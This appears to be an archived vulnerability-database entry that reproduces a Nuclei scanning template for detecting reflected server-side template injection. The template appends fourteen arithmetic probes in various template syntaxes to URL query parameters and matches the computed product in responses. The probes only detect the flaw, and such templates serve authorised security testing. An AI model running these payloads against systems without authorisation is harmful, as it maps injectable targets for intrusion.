---
title: 'reflection-ssti: Reflected SSTI Arithmetic Based'
cve: ''
severity: 中危
type: ''
vendor: ''
product: reflection-ssti
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/reflection-ssti.yaml
biupoc_url: https://poc.biu.life/ti/xeSOgmWg-gwyNh6GpWUD9YGt3T_ECgyNa8W-XWnO4QraEKRB4UsoIeItIlSd5HPlrshZDqFrMekDhNUVfo8xnbKQbBI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/reflection-ssti.yaml
- https://0xss0rz.gitbook.io/0xss0rz/pentest/web-attacks/ssti
---

# reflection-ssti: Reflected SSTI Arithmetic Based

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xeSOgmWg-gwyNh6GpWUD9YGt3T_ECgyNa8W-XWnO4QraEKRB4UsoIeItIlSd5HPlrshZDqFrMekDhNUVfo8xnbKQbBI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：reflection-ssti
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: reflection-ssti

info:
  name: Reflected SSTI Arithmetic Based
  author: pdteam
  severity: medium
  reference:
    - https://github.com/zaproxy/zap-extensions/blob/2d9898900abe85a47b9fe0ceb85ec39070816b98/addOns/ascanrulesAlpha/src/main/java/org/zaproxy/zap/extension/ascanrulesAlpha/SstiScanRule.java
    - https://github.com/DiogoMRSilva/websitesVulnerableToSSTI#list-of-seversneeds-update
  metadata:
    max-request: 14
  tags: ssti,dast,vuln

variables:
  first: "{{rand_int(1000, 9999)}}"
  second: "{{rand_int(1000, 9999)}}"
  result: "{{to_number(first)*to_number(second)}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    skip-variables-check: true
    payloads:
      ssti:
        - '{{concat("${", "{{first}}*{{second}}", "}")}}'
        - '{{concat("{{", "{{first}}*{{second}}", "}}")}}'
        - '{{concat("<%=", "{{first}}*{{second}}", "%>")}}'
        - '{{concat("{", "{{first}}*{{second}}", "}")}}'
        - '{{concat("{{{", "{{first}}*{{second}}", "}}}")}}'
        - '{{concat("${{", "{{first}}*{{second}}", "}}")}}'
        - '{{concat("#{", "{{first}}*{{second}}", "}")}}'
        - '{{concat("[[", "{{first}}*{{second}}", "]]")}}'
        - '{{concat("{{=", "{{first}}*{{second}}", "}}")}}'
        - '{{concat("[[${", "{{first}}*{{second}}", "}]]")}}'
        - '{{concat("${xyz|", "{{first}}*{{second}}", "}")}}'
        - '{{concat("#set($x=", "{{first}}*{{second}}", ")${x}")}}'
        - '{{concat("@(", "{{first}}*{{second}}", ")")}}'
        - '{{concat("{@", "{{first}}*{{second}}", "}")}}'

    fuzzing:
      - part: query
        type: postfix
        fuzz:
          - "{{ssti}}"

    stop-at-first-match: true
    matchers:
      - type: word
        part: body
        words:
          - "{{result}}"
# digest: 4a0a00473045022100e42debf5595abb6137887005ecbe2ff1d3c4d8233e2ae2fc6514ccfc5914e874022079c61495b271176d5379854afbd839170a1a63d1c96f1ddd5455fa6274140ac4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_reflection-ssti-reflected-ssti-arithmetic-based.yaml`](../../pocs/2025/2025_reflection-ssti-reflected-ssti-arithmetic-based.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/reflection-ssti.yaml
- https://0xss0rz.gitbook.io/0xss0rz/pentest/web-attacks/ssti
